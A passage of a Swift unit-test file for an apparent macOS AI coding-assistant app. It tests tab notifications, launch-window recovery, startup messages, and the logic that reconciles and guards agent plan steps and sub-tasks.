        let after = (1...3).map { tab("t\($0)", .done, outcome: .completed, title: "Tab \($0)") }
        let out = settle(&p, before, after)
        runner.expect(out.count, equals: 1, "coalesced")
        runner.expect(out.first?.title, equals: "3 tabs finished", "title")
        runner.expect(out.first?.body, equals: "Tab 1, Tab 2, Tab 3", "names")
        runner.expect(out.first?.tabIds, equals: ["t1", "t2", "t3"], "ids in order; the click selects the first")
    }
    runner.test("more than three names are cut with a count") {
        var p = TabNotificationPlanner()
        let before = (1...5).map { tab("t\($0)", .working, title: "T\($0)") }
        let after = (1...5).map { tab("t\($0)", .failed, outcome: .error, title: "T\($0)") }
        let out = settle(&p, before, after)
        runner.expect(out.first?.title, equals: "5 tabs failed", "title")
        runner.expect(out.first?.body, equals: "T1, T2, T3 and 2 more", "body")
    }
    runner.test("different kinds in one burst stay separate, attention first") {
        var p = TabNotificationPlanner()
        let before = [tab("a", .working, title: "A"), tab("b", .working, title: "B"), tab("c", .idle, title: "C")]
        let after = [tab("a", .done, outcome: .completed, title: "A"), tab("b", .failed, outcome: .error, title: "B"), tab("c", .needsYou(1), title: "C")]
        let out = settle(&p, before, after)
        runner.expect(out.map(\.kind), equals: [.needsYou, .failed, .finished], "order")
    }
    runner.test("the selected tab is not announced while the app is in front, but is when it is not") {
        var p = TabNotificationPlanner()
        runner.expect(settle(&p, [tab("a", .working)], [tab("a", .done, outcome: .completed)], selected: "a", frontmost: true).isEmpty, "selected + frontmost")
        var q = TabNotificationPlanner()
        runner.expect(settle(&q, [tab("a", .working)], [tab("a", .done, outcome: .completed)], selected: "a", frontmost: false).count, equals: 1, "selected, app in the background")
        var r = TabNotificationPlanner()
        runner.expect(settle(&r, [tab("a", .working)], [tab("a", .done, outcome: .completed)], selected: "b", frontmost: true).count, equals: 1, "another tab is selected")
    }
    runner.test("the selected tab drops out of a group without losing the others") {
        var p = TabNotificationPlanner()
        let before = [tab("a", .working, title: "A"), tab("b", .working, title: "B")]
        let after = [tab("a", .done, outcome: .completed, title: "A"), tab("b", .done, outcome: .completed, title: "B")]
        let out = settle(&p, before, after, selected: "a", frontmost: true)
        runner.expect(out.first?.title, equals: "B", "the one that remains is named, not counted")
        runner.expect(out.first?.tabIds, equals: ["b"], "ids")
    }
    runner.test("an event whose tab has since moved on is dropped at flush time") {
        var p = TabNotificationPlanner()
        p.observe([tab("a", .working)], now: t0)
        p.observe([tab("a", .done, outcome: .completed)], now: t0.addingTimeInterval(0.1))
        let resumed = p.flush(now: t0.addingTimeInterval(3), current: [tab("a", .working)], selectedId: nil, appIsFrontmost: false)
        runner.expect(resumed.isEmpty, "it started another turn")
        var q = TabNotificationPlanner()
        q.observe([tab("a", .working)], now: t0)
        q.observe([tab("a", .idle, outcome: .completed)], now: t0.addingTimeInterval(0.1))
        runner.expect(q.flush(now: t0.addingTimeInterval(3), current: [tab("a", .waiting)], selectedId: nil, appIsFrontmost: false).isEmpty, "the snapshot then said it waits on a job")
        var r = TabNotificationPlanner()
        r.observe([tab("a", .working)], now: t0)
        r.observe([tab("a", .done, outcome: .completed)], now: t0.addingTimeInterval(0.1))
        runner.expect(r.flush(now: t0.addingTimeInterval(3), current: [], selectedId: nil, appIsFrontmost: false).isEmpty, "the tab was closed")
    }
    runner.test("a second event for the same tab replaces the queued one") {
        var p = TabNotificationPlanner()
        p.observe([tab("a", .working)], now: t0)
        p.observe([tab("a", .done, outcome: .completed)], now: t0.addingTimeInterval(0.1))
        p.observe([tab("a", .working)], now: t0.addingTimeInterval(0.2))
        p.observe([tab("a", .done, outcome: .completed)], now: t0.addingTimeInterval(0.3))
        runner.expect(p.flush(now: t0.addingTimeInterval(3), current: [tab("a", .done, outcome: .completed)], selectedId: nil, appIsFrontmost: false).count, equals: 1, "one, not two")
    }
    runner.test("a tab's name falls back the way the Sessions pane does") {
        runner.expect(TabNotificationTitle.make(entryTitle: "fix\nlogin", isDraft: false, id: "abcdef123456"), equals: "fix login", "newline folded")
        runner.expect(TabNotificationTitle.make(entryTitle: String(repeating: "x", count: 60), isDraft: false, id: "i").count, equals: SessionDisplayName.maxLength, "long titles are cut with an ellipsis, at the tab strip's length (R2-02)")
        runner.expect(TabNotificationTitle.make(entryTitle: "  ", isDraft: false, id: "abcdef123456"), equals: "abcdef12", "id prefix")
        runner.expect(TabNotificationTitle.make(entryTitle: nil, isDraft: true, id: "abcdef123456"), equals: "New chat", "draft")
    }
    runner.test("an identifier is stable per kind and tabs, so a repeat replaces instead of stacking") {
        var p = TabNotificationPlanner()
        let out = settle(&p, [tab("a", .working)], [tab("a", .done, outcome: .completed)])
        runner.expect(out.first?.identifier, equals: "marvin.tab.finished.a", "identifier")
    }
}

runner.suite("confirm sheet (N-02)") {
    runner.test("the header names the tab and its branch") {
        runner.expect(ConfirmSheetText.askedBy(tabTitle: "fix login", branch: "marvin/tab/fix-login"), equals: "Tab \u{201C}fix login\u{201D} \u{B7} marvin/tab/fix-login", "both")
        runner.expect(ConfirmSheetText.askedBy(tabTitle: "fix login", branch: nil), equals: "Tab \u{201C}fix login\u{201D}", "title only")
        runner.expect(ConfirmSheetText.askedBy(tabTitle: nil, branch: "main"), equals: "Branch main", "branch only")
        runner.expect(ConfirmSheetText.askedBy(tabTitle: " ", branch: ""), equals: nil, "nothing to say")
        runner.expect(ConfirmSheetText.askedBy(tabTitle: String(repeating: "y", count: 90), branch: nil)?.count ?? 0, equals: 66, "a long title is cut")
    }
}

runner.suite("launch window check (F-01)") {
    let screen = ScreenArea(x: 0, y: 0, width: 2560, height: 1410)
    func win(visible: Bool = true, mini: Bool = false, main: Bool = true, x: Double = 100, y: Double = 100, w: Double = 1440, h: Double = 900) -> WindowProbe {
        WindowProbe(title: "MARVIN", identifier: "marvin-main", isVisible: visible, isMiniaturized: mini, isMainCandidate: main, x: x, y: y, width: w, height: h)
    }
    runner.test("a visible main window on a screen needs nothing") {
        runner.expect(LaunchWindowCheck.decide(windows: [win()], screens: [screen]), equals: .none, "fine")
    }
    runner.test("no window at all is what the second `open` fixed: ask for a reopen") {
        runner.expect(LaunchWindowCheck.decide(windows: [], screens: [screen]), equals: .reopen, "none")
        runner.expect(LaunchWindowCheck.decide(windows: [win(main: false)], screens: [screen]), equals: .reopen, "only a panel or status item")
    }
    runner.test("a window that exists but is hidden or minimised is brought forward") {
        runner.expect(LaunchWindowCheck.decide(windows: [win(visible: false)], screens: [screen]), equals: .bringForward(index: 0, recenter: false), "hidden")
        runner.expect(LaunchWindowCheck.decide(windows: [win(mini: true)], screens: [screen]), equals: .bringForward(index: 0, recenter: false), "miniaturised")
    }
    runner.test("a visible window that is off every screen is pulled back") {
        runner.expect(LaunchWindowCheck.decide(windows: [win(x: 5000, y: 5000)], screens: [screen]), equals: .bringForward(index: 0, recenter: true), "off screen")
        runner.expect(LaunchWindowCheck.decide(windows: [win(x: 5000, y: 5000)], screens: []), equals: .none, "no screen information: do not guess")
    }
    runner.test("a visible secondary window does not hide a missing main window") {
        let about = WindowProbe(title: "About MARVIN", identifier: nil, isVisible: true, isMiniaturized: false, isMainCandidate: false, x: 10, y: 10, width: 300, height: 200)
        runner.expect(LaunchWindowCheck.decide(windows: [about], screens: [screen]), equals: .reopen, "about only")
        runner.expect(LaunchWindowCheck.decide(windows: [about, win(visible: false)], screens: [screen]), equals: .bringForward(index: 1, recenter: false), "index points at the main one")
    }
    runner.test("one visible main window among hidden ones is enough") {
        runner.expect(LaunchWindowCheck.decide(windows: [win(visible: false), win()], screens: [screen]), equals: .none, "second is visible")
    }
    runner.test("the log line carries what the next occurrence needs") {
        let line = LaunchWindowCheck.logLine(label: "launch+2.0s", windows: [win(visible: false)], appIsActive: false, appIsHidden: false, screens: [screen], decision: .bringForward(index: 0, recenter: false))
        for needle in ["launch+2.0s", "windows=1", "visible=false", "marvin-main", "frame=100,100,1440x900", "active=false", "decision=bringForward"] {
            runner.expect(line.contains(needle), "contains \(needle)")
        }
        runner.expect(LaunchWindowCheck.logLine(label: "x", windows: [], appIsActive: true, appIsHidden: false, screens: [], decision: .reopen).contains("windows=0"), "empty")
    }
}

runner.suite("startup screens (F-02, F-03)") {
    runner.test("connecting is quiet at first, then says how long and that tabs are being restored") {
        let a = StartupScreenText.connecting(elapsed: 1.2, tabCount: 14)
        runner.expect(a.headline, equals: "Connecting to MARVIN's engine\u{2026}", "headline")
        runner.expect(a.detail, equals: nil, "no detail in the first seconds")
        runner.expect(!a.offersLog, "no log button yet")
        let b = StartupScreenText.connecting(elapsed: 7.4, tabCount: 14)
        runner.expect(b.detail, equals: "Still starting (7 s). Your 14 tabs are restored as soon as it answers.", "tabs")
        runner.expect(StartupScreenText.connecting(elapsed: 7, tabCount: 1).detail, equals: "Still starting (7 s). Your tab is restored as soon as it answers.", "one tab")
        runner.expect(StartupScreenText.connecting(elapsed: 7, tabCount: 0).detail, equals: "Still starting (7 s).", "no tabs")
        runner.expect(StartupScreenText.connecting(elapsed: 7, tabCount: nil).detail, equals: "Still starting (7 s).", "unknown")
    }
    runner.test("after a sensible time it stops pretending and offers the log") {
        let c = StartupScreenText.connecting(elapsed: 25, tabCount: 14)
        runner.expect(c.detail?.contains("longer than usual") ?? false, "says so")
        runner.expect(c.detail?.contains("25 s") ?? false, "still counts")
        runner.expect(c.offersLog, "log offered")
        runner.expect(StartupScreenText.connecting(elapsed: 95, tabCount: nil).detail?.contains("1 min") ?? false, "minutes")
        runner.expect(StartupScreenText.connecting(elapsed: 19.9, tabCount: nil).offersLog == false, "threshold is 20 s")
    }
    runner.test("the installed app never tells its user to run a repository command") {
        let t = StartupScreenText.offline(isBundled: true, logPath: "~/Library/Logs/MARVIN/sidecar.log")
        let all = ([t.headline, t.explanation] + t.steps).joined(separator: " ")
        runner.expect(!all.contains("bin/marvin"), "no repo command")
        runner.expect(!all.contains("repo"), "no repo")
        runner.expect(!t.showsDeveloperCommand, "no developer block")
        runner.expect(all.contains("sidecar.log"), "says where the log is")
        runner.expect(all.contains("Retry"), "names the retry button")
    }
    runner.test("a development build keeps the developer instructions") {
        let t = StartupScreenText.offline(isBundled: false, logPath: "x")
        runner.expect(t.showsDeveloperCommand, "developer block")
        runner.expect(t.developerCommand, equals: "bin/marvin start", "command")
    }
    runner.test("the tabs a relaunch restores are counted without guessing the project") {
        runner.expect(StartupScreenText.savedTabCount(saved: ["p": ["a", "b", "a"]], activeProjectId: "p"), equals: 2, "active project, deduped")
        runner.expect(StartupScreenText.savedTabCount(saved: ["p": ["a", "b"]], activeProjectId: nil), equals: 2, "one project saved, none active yet")
        runner.expect(StartupScreenText.savedTabCount(saved: ["p": ["a"], "q": ["b", "c"]], activeProjectId: nil), equals: nil, "several projects: unknown")
        runner.expect(StartupScreenText.savedTabCount(saved: ["p": ["a"]], activeProjectId: "other"), equals: nil, "active project has none saved")
        runner.expect(StartupScreenText.savedTabCount(saved: [:], activeProjectId: nil), equals: nil, "nothing saved")
    }
}

// MARK: - PlanRebaseGuard (ADR-0052)

runner.suite("plan-rebase-guard") {
    // The plan whose corruption motivated the guard: 13 remediation steps.
    let planSteps = [
        "G-1 shared footer fragment rendering in three templates",
        "G-1-retro count already-exported PDFs without the footer",
        "G-2 acquisition run the pdf skill on the fetched guide",
        "CL-1 documents to report link status flip",
        "CL-2 evidence pack signing",
        "CL-4 audit log detail fields",
        "CL-5 summary CSV parity",
        "CL-7 shipping gate not null",
        "CL-8 address lines",
        "readiness checklist for the 2.0 release",
        "cross register feeder completeness pass",
        "gap register severity triage",
        "remediation roadmap decisions",
    ].map { PlanTextMatch.normalize($0) }

    runner.test("re-based foreign batch is distrusted (the 2026-07-02 corruption)") {
        // 18 micro-tasks about a different workstream, tagged [1]..[18] —
        // exactly what the model emitted after a manual interruption.
        let texts = (1...18).map { "Implement service wiring micro task number \($0) for the signal endpoint" }
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: Array(1...18), taggedTexts: texts, stepIds: planSteps)
        runner.expect(rebased, "tags 1..18 vs a 13-step plan with unrelated texts must be distrusted")
    }

    runner.test("legitimate partial update keeps its tags") {
        // Model updates steps 4 and 7 with reworded-but-related text.
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: [4, 7],
            taggedTexts: ["CL-1 documents to report link", "CL-5 summary CSV parity check"],
            stepIds: planSteps)
        runner.expect(!rebased, "a 2-item related update is below the batch floor and must pass")
    }

    runner.test("full-plan update with rewordings keeps its tags (K == step count)") {
        // Same count as the plan → never guarded, even with heavy rewording.
        let texts = (1...13).map { "step \($0) reworded entirely differently" }
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: Array(1...13), taggedTexts: texts, stepIds: planSteps)
        runner.expect(!rebased, "K == plan step count is a full-plan update, not a re-base")
    }

    runner.test("consecutive-from-1 batch whose texts MATCH their steps passes") {
        let texts = [
            "G-1 shared footer fragment rendering in three templates",
            "G-1-retro count already-exported PDFs without the footer",
            "G-2 acquisition run the pdf skill on the fetched guide",
        ]
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: [1, 2, 3], taggedTexts: texts, stepIds: planSteps)
        runner.expect(!rebased, "matching texts prove the ordinals are honest")
    }

    runner.test("non-consecutive tags are never treated as a re-base") {
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: [2, 5, 9],
            taggedTexts: ["unrelated a", "unrelated b", "unrelated c"],
            stepIds: planSteps)
        runner.expect(!rebased, "scattered ordinals are targeted updates; per-item handling applies")
    }

    runner.test("all-out-of-range consecutive batch is distrusted") {
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: [1, 2, 3, 4],
            taggedTexts: ["x1", "x2", "x3", "x4"],
            stepIds: ["only step one", "only step two"].map(PlanTextMatch.normalize))
        runner.expect(rebased, "4 consecutive tags against a 2-step plan with foreign texts")
    }

    runner.test("empty plan never trips the guard") {
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: [1, 2, 3], taggedTexts: ["a", "b", "c"], stepIds: [])
        runner.expect(!rebased, "no steps → nothing to corrupt → no guard")
    }
}

runner.suite("plan-text-match") {
    runner.test("normalize folds case, punctuation, and runs") {
        runner.expect(
            PlanTextMatch.normalize("  [7] Implement — the *Widget*!  "),
            equals: "7 implement the widget",
            "canonical form")
    }
    runner.test("matches requires length for containment") {
        runner.expect(PlanTextMatch.matches("abcdef", "abcdefgh"), "long containment matches")
        runner.expect(!PlanTextMatch.matches("ab", "abcd"), "short containment rejected")
    }
}

// MARK: - PlanProgress.reconcile (ADR-0049 — the roadmap-claimed logic test)

runner.suite("plan-reconcile") {
    func seedSteps() -> [PlanStep] {
        [
            PlanStep(content: "Design the gate policy for browser tools"),
            PlanStep(content: "Implement the confirm registry timeout"),
            PlanStep(content: "Verify the change end to end in the app"),
        ]
    }

    runner.test("[N] tag links a reworded item to its step by ordinal") {
        let out = PlanProgress.reconcile(
            steps: seedSteps(),
            with: [TodoItem(content: "[2] Registry timeout — totally reworded", status: "completed", activeForm: nil)])
        runner.expect(out[1].status, equals: "completed", "step 2 completes via its tag despite rewording")
        runner.expect(out[0].status, equals: "pending", "step 1 untouched")
        runner.expect(out.count, equals: 3, "no step added or erased")
    }

    runner.test("[N.M] tag nests as a sub-task of step N") {
        let out = PlanProgress.reconcile(
            steps: seedSteps(),
            with: [TodoItem(content: "[1.1] Enumerate the observational tools", status: "in_progress", activeForm: nil)])
        runner.expect(out[0].subtasks.count, equals: 1, "sub-task nested under step 1")
        runner.expect(out[0].subtasks.first?.key, equals: "1.1", "stable join key recorded")
        runner.expect(out[0].status, equals: "in_progress", "parent reflects sub-task activity")
    }

    runner.test("keyed sub-task re-matches by key across rewording (de-dup)") {
        var steps = PlanProgress.reconcile(
            steps: seedSteps(),
            with: [TodoItem(content: "[1.1] Enumerate the observational tools", status: "in_progress", activeForm: nil)])
        steps = PlanProgress.reconcile(
            steps: steps,
            with: [TodoItem(content: "[1.1] Enumerate observation-only browser tools (reworded)", status: "completed", activeForm: nil)])
        runner.expect(steps[0].subtasks.count, equals: 1, "rephrased keyed sub-task updates in place, no duplicate")
        runner.expect(steps[0].subtasks.first?.status, equals: "completed", "status carried by key match")
    }

    runner.test("untagged item falls back to fuzzy content match") {
        let out = PlanProgress.reconcile(
            steps: seedSteps(),
            with: [TodoItem(content: "Implement the confirm registry timeout", status: "in_progress", activeForm: nil)])
        runner.expect(out[1].status, equals: "in_progress", "fuzzy backstop still links untagged items")
    }

    runner.test("unmatched untagged item nests instead of clobbering the plan") {
        var steps = seedSteps()
        steps[0].status = "in_progress"
        let out = PlanProgress.reconcile(
            steps: steps,
            with: [TodoItem(content: "Chase a surprise dependency upgrade", status: "pending", activeForm: nil)])
        runner.expect(out.count, equals: 3, "plan steps never erased by a foreign item")
        runner.expect(out[0].subtasks.count, equals: 1, "unmatched work nests under the active step")
    }

    runner.test("full roll-up: all sub-tasks done completes the parent") {
        var steps = seedSteps()
        steps = PlanProgress.reconcile(steps: steps, with: [
            TodoItem(content: "[3.1] Drive the flow in the app", status: "completed", activeForm: nil),
            TodoItem(content: "[3.2] Capture the screenshot", status: "completed", activeForm: nil),
        ])
        runner.expect(steps[2].status, equals: "completed", "parent auto-completes when every sub-task is done")
    }

    runner.test("partial roll-up: mixed sub-tasks hold the parent at in_progress") {
        let out = PlanProgress.reconcile(steps: seedSteps(), with: [
            TodoItem(content: "[3.1] Drive the flow in the app", status: "completed", activeForm: nil),
            TodoItem(content: "[3.2] Capture the screenshot", status: "pending", activeForm: nil),
        ])
        runner.expect(out[2].status, equals: "in_progress", "partial sub-task progress → in_progress, never completed")
    }
}

// MARK: - Hard completion invariant (ADR-0049 addendum — v0.1.50 claim)

runner.suite("plan-completion-invariant") {
    runner.test("model-declared completed is overridden while a sub-task is still listed open") {
        // The step-[10] bug as it actually happened: the batch carries `[10]
        // completed` AND its `[10.x]` rows still pending. The open rows are the
        // remaining work and they win. (ADR-0106 narrowed this to rows the
        // batch still LISTS — see plan-supersession for the omitted case.)
        var step = PlanStep(content: "Operator console panel", status: "pending")
        step.subtasks = [TodoItem(content: "DoD sub-item", status: "pending", activeForm: nil, key: "1.1")]
        let out = PlanProgress.reconcile(
            steps: [step],
            with: [
                TodoItem(content: "[1] Operator console panel", status: "completed", activeForm: nil),
                TodoItem(content: "[1.1] DoD sub-item", status: "pending", activeForm: nil),
            ])
        runner.expect(out[0].status, equals: "in_progress",
                      "a step owning open sub-tasks can never read completed (the step-[10] bug)")
        runner.expect(out[0].subtasks.first?.status, equals: "pending", "the listed open row stays open")
    }

    runner.test("completed iff EVERY sub-task completed") {
        var step = PlanStep(content: "Operator console panel", status: "pending")
        step.subtasks = [
            TodoItem(content: "DoD sub-item", status: "completed", activeForm: nil, key: "1.1"),
            TodoItem(content: "Tests sub-item", status: "completed", activeForm: nil, key: "1.2"),
        ]
        let out = PlanProgress.reconcile(steps: [step], with: [])
        runner.expect(out[0].status, equals: "completed", "all sub-tasks done → parent completed")
    }

    runner.test("all-pending sub-tasks with a pending parent stay pending") {
        var step = PlanStep(content: "Operator console panel", status: "pending")
        step.subtasks = [TodoItem(content: "DoD sub-item", status: "pending", activeForm: nil, key: "1.1")]
        let out = PlanProgress.reconcile(steps: [step], with: [])
        runner.expect(out[0].status, equals: "pending", "no activity anywhere → pending, not in_progress")
    }

    runner.test("steps without sub-tasks keep their model-declared status") {
        let out = PlanProgress.reconcile(
            steps: [PlanStep(content: "A leaf step", status: "pending")],
            with: [TodoItem(content: "[1] A leaf step", status: "completed", activeForm: nil)])
        runner.expect(out[0].status, equals: "completed", "invariant only governs steps that own sub-tasks")
    }
}

// MARK: - Snapshot semantics, lenient tags, bucket-free guard (ADR-0106 — the 2026-09-08 stuck plan)

runner.suite("plan-tag-grammar") {
    runner.test("[N] and [N.M] parse as before") {
        let a = PlanTag.parseFull("[2] Wire the gate")
        runner.expect(a.steps == 2...2 && a.sub == nil && a.text == "Wire the gate", "[N]")
        let b = PlanTag.parseFull("[2.3] Cover it")
        runner.expect(b.steps == 2...2 && b.sub == "3" && b.text == "Cover it", "[N.M]")
        runner.expect(PlanTag.parse("[2.3] Cover it").sub, equals: "3", "parse() still exposes the sub-key")
    }
    runner.test("[N-M] is a range of steps") {
        let r = PlanTag.parseFull("[3-8] Full help-surface feature shipped as MR !42")
        runner.expect(r.steps == 3...8 && r.sub == nil, "range parsed")
        runner.expect(r.text, equals: "Full help-surface feature shipped as MR !42", "tag stripped")
        runner.expect(PlanTag.parse("[3-8] x").step, equals: 3, "parse() reports the first step")
    }
    runner.test("letter-suffixed and dotted sub-keys are sub-tasks, not prose") {
        let a = PlanTag.parseFull("[8.1a] Fix auth-setup-dev.sh")
        runner.expect(a.steps == 8...8 && a.sub == "1a", "[N.Ma]")
        let b = PlanTag.parseFull("[1.5d] Rewrite the guard")
        runner.expect(b.sub, equals: "5d", "[N.Md]")
        let c = PlanTag.parseFull("[2.1.3] third level")
        runner.expect(c.steps == 2...2 && c.sub == "1.3", "[N.M.x]")
    }
    runner.test("nonsense tags stay untagged") {
        runner.expect(PlanTag.parseFull("[8-3] descending").steps == nil, "descending range")
        runner.expect(PlanTag.parseFull("[3-8.1] range with sub").steps == nil, "range + sub-key")
        runner.expect(PlanTag.parseFull("no tag here").steps == nil, "plain prose")
        runner.expect(PlanTag.parseFull("[1-1000] the bound").steps == 1...1000, "at the bound")
        runner.expect(PlanTag.parseFull("[1001] past it").steps == nil, "past the bound")
        runner.expect(PlanTag.parseFull("[0-9223372036854775807] huge").steps == nil, "huge range")
        runner.expect(PlanTag.parseFull("[99999999999999999999] no Int").steps == nil, "not an Int")
    }
}

runner.suite("plan-rebase-guard-adr-0106") {
    // The 9 steps the model was shown on 2026-09-08: eight real ones plus the
    // synthetic bucket. Ids are normalized content.
    let realSteps = [
        "Triage and fix red main (#1234567890) — first, on its own branch off main. Get the failing job + log; reproduce locally; fix; pr-review; commit, push, MR; confirm MR and main pipeline green",
        "ADR — App help surface: versioned help articles, read-receipt ledger, storage disclosure without consent",
        "Cheap real wins (single-layer): self-host fonts in the SPA; footer attribution; duplicate FooterControl",
        "Versioned help content (single source): apps/web/help/<doc>/<version>.md + manifest.json",
        "In-app help pages + storage preferences (SPA slice): routes /help/intro etc.",
        "Read-receipt ledger — tracer bullet through every layer",
        "SPA gate in the app layout (last): ADMIN + not read → blocking screen",
        "Ship: pr-review + security-audit, /graphify --update, commit on a new branch off green main, push to gitlab, MR via push options",
    ].map(PlanTextMatch.normalize)
    let closeOut = [
        "Triage and fix red main (#1234567890): root-cause, fix, pr-review/security-audit, merge to main (a1b2c3d4), tag v1.2.3",
        "ADR-0012 authored, critiqued, approved",
        "Cheap wins (commit b2c3d4e5)",
        "Versioned help content (commit c3d4e5f6)",
        "In-app help pages + storage preferences (commit d4e5f6a7)",
        "Read-receipt ledger (commit e5f6a7b8)",
        "SPA read-receipt gate (commit f6a7b8c9)",
        "Ship: pr-review + security-audit, push, MR !42 green, graph refreshed",
    ]

    runner.test("terse close-out summaries are RELATED to their steps by token overlap") {
        var related = 0
        for (i, t) in closeOut.enumerated()
        where PlanTextMatch.related(realSteps[i], PlanTextMatch.normalize(t)) { related += 1 }
        runner.expect(related >= 6, "at least 6 of 8 summaries relate (got \(related))")
        runner.expect(!PlanTextMatch.related(
            PlanTextMatch.normalize("Implement service wiring micro task number 5 for the signal endpoint"),
            realSteps[2]), "the 2026-07-02 foreign text still shares nothing")
    }

    runner.test("honest 1..8 close-out against 8 real steps + a bucket is NOT a re-base") {
        // Even with the OLD containment test the bucket exclusion alone settles
        // it (K == real step count); the relatedness test is belt-and-braces.
        let rebased = PlanRebaseGuard.looksRebased(
            taggedSteps: Array(1...8), taggedTexts: closeOut, stepIds: realSteps)
        runner.expect(!rebased, "K == real step count → full-plan update")
        let partial = PlanRebaseGuard.looksRebased(
            taggedSteps: Array(1...7), taggedTexts: Array(closeOut.prefix(7)), stepIds: realSteps)
        runner.expect(!partial, "K=7 ≠ 8 but the texts are about their steps → trusted")
    }
}

runner.suite("plan-supersession") {
    func step(_ c: String, _ subs: [TodoItem] = []) -> PlanStep {
        var s = PlanStep(content: c); s.subtasks = subs; return s
    }
    func sub(_ c: String, _ st: String, key: String? = nil) -> TodoItem {
        TodoItem(content: c, status: st, activeForm: nil, key: key)
    }

    runner.test("a stale row the closing batch no longer lists is superseded, not a veto") {
        let seeded = [step("Triage red main", [
            sub("Deploy and confirm", "completed", key: "1.1"),
            sub("Implement the grant clause", "pending", key: "1.5"),
            sub("[1.7a] Run pr-review skill on the diff", "in_progress"),
        ])]
        let out = PlanProgress.reconcile(steps: seeded, with: [
            TodoItem(content: "[1] Triage red main: root-caused, fixed, merged (a1b2c3d4)", status: "completed", activeForm: nil),
            TodoItem(content: "[1.1] Deploy and confirm", status: "completed", activeForm: nil),
        ])
        runner.expect(out[0].status, equals: "completed", "the model's close-out is honoured")
        let statuses = out[0].subtasks.map(\.status)
        runner.expect(statuses, equals: ["completed", TodoItem.superseded, TodoItem.superseded], "dropped rows superseded")
        runner.expect(out[0].subtasks.count, equals: 3, "nothing deleted — the file keeps the evidence")
    }

    runner.test("a row still listed open in the closing batch keeps its veto (ADR-0049 unchanged)") {
        let seeded = [step("Ship", [sub("Write the gate E2E spec", "pending", key: "1.1")])]
        let out = PlanProgress.reconcile(steps: seeded, with: [
            TodoItem(content: "[1] Ship", status: "completed", activeForm: nil),
            TodoItem(content: "[1.1] Write the gate E2E spec", status: "pending", activeForm: nil),
        ])
        runner.expect(out[0].status, equals: "in_progress", "listed-open row still blocks")
        runner.expect(out[0].subtasks.first?.status, equals: "pending", "and is not superseded")
    }

    runner.test("nothing is superseded unless the batch closes the parent") {
        let seeded = [step("Ship", [sub("Old row", "pending", key: "1.1")])]
        let out = PlanProgress.reconcile(steps: seeded, with: [
            TodoItem(content: "[1.2] New row", status: "in_progress", activeForm: nil),
        ])
        runner.expect(out[0].subtasks[0].status, equals: "pending", "an in-flight step keeps its open rows")
        runner.expect(out[0].status, equals: "in_progress", "parent in progress")
    }

    runner.test("superseded is sticky and never counts as done on its own") {
        var s = step("Ship", [sub("Dropped", TodoItem.superseded, key: "1.1")])
        s.status = "in_progress"
        let out = PlanProgress.reconcile(steps: [s], with: [
            TodoItem(content: "[1] Ship", status: "in_progress", activeForm: nil),
        ])
        runner.expect(out[0].status, equals: "in_progress",
                      "all rows superseded + parent not closed → not completed")
        runner.expect(out[0].subtasks[0].status, equals: TodoItem.superseded, "stays superseded")
    }

    runner.test("range tag closes every step it spans") {
        let out = PlanProgress.reconcile(
            steps: (1...5).map { step("Step number \($0) of the plan") },
            with: [TodoItem(content: "[2-4] Shipped together", status: "completed", activeForm: nil)])
        runner.expect(out.map(\.status), equals: ["pending", "completed", "completed", "completed", "pending"], "2..4 closed")
    }

    runner.test("letter-suffixed sub-key nests under its step with a stable key") {
        let out = PlanProgress.reconcile(
            steps: [step("One"), step("Two")],
            with: [TodoItem(content: "[2.1a] Fix the dev script", status: "completed", activeForm: nil)])
        runner.expect(out[1].subtasks.first?.key, equals: "2.1a", "key carries the suffix")
        runner.expect(out[0].subtasks.isEmpty, "not misnested under step 1")
    }

    runner.test("REPLAY 2026-09-08: the final close-out batch completes a plan the old rules froze at 5/9") {
        // Stored state as found in abcd1234….plans.json, reduced to what matters.
        var steps = [
            step("Triage and fix red main (#1234567890) — first, on its own branch off main", [
                sub("Deploy v1.2.3 and confirm the sample workspace provisioning retry succeeds", "completed", key: "1.1"),
                sub("Confirm the four prod alerts actually cleared in Grafana", "completed", key: "1.2"),
                sub("Implement fix: migration grant clause + safe role-elevation", "pending", key: "1.5"),
                sub("pr-review + security-audit, commit, push, MR, confirm MR + main pipeline green", "pending", key: "1.7"),
                sub("[1.7a] Run pr-review skill on the diff", "in_progress"),
                sub("[1.7c] Commit, push to gitlab, open MR, confirm MR + main pipeline green", "pending"),
            ]),
            step("ADR — App help surface: versioned help articles, read-receipt ledger"),
            step("Cheap real wins (single-layer): self-host fonts in the SPA"),
            step("Versioned help content (single source)"),
            step("In-app help pages + storage preferences (SPA slice)", [
                sub("Add a help-content loader", "in_progress", key: "5.1"),
                sub("Add /help/intro and the other routes", "pending", key: "5.2"),
                sub("Verify: vitest, copy gate, typecheck", "pending", key: "5.5"),
            ]),
            step("Read-receipt ledger — tracer bullet through every layer"),
            step("SPA gate in the app layout (last)"),
            step("Ship: pr-review + security-audit, graphify update, push, MR", [
                sub("Full local dev stack unblocked", "completed", key: "8.1"),
                sub("Dedicated gate E2E spec written", "completed", key: "8.2"),
                sub("Confirm MR !42 pipeline green on final commit 0a1b2c3d", "in_progress", key: "8.3"),
            ]),
            step("Additional work", [
                sub("[8.1c] Confirm 344/344 Playwright suite green with the gate live", "in_progress"),
            ]),
        ]
        for i in [1, 2, 3, 5, 6] { steps[i].status = "completed" }
        for i in [0, 4, 7, 8] { steps[i].status = "in_progress" }
        let before = Plan(id: "p", title: "P", text: "", path: nil, steps: steps)
        runner.expect(before.doneCount, equals: 5, "starts at the observed 5/9")

        // The 14:12:04Z TodoWrite, verbatim shape.
        let batch = [
            TodoItem(content: "[1] Triage and fix red main (#1234567890): root-cause, fix, pr-review/security-audit, merge to main (a1b2c3d4), tag v1.2.3", status: "completed", activeForm: nil),
            TodoItem(content: "[1.1] Deploy v1.2.3 and confirm the sample workspace provisioning retry succeeds", status: "completed", activeForm: nil),
            TodoItem(content: "[1.2] Confirm the four prod alerts actually cleared in Grafana", status: "completed", activeForm: nil),
            TodoItem(content: "[2-8] Full legal-surface feature shipped: ADR-0012, fonts/footer fix, versioned content, in-app pages, read-receipt ledger, SPA gate, MR !42", status: "completed", activeForm: nil),
            TodoItem(content: "[8.1] Full local dev stack unblocked, 689-test Playwright suite run, dedicated gate E2E spec caught and fixed a real @Transactional bug", status: "completed", activeForm: nil),
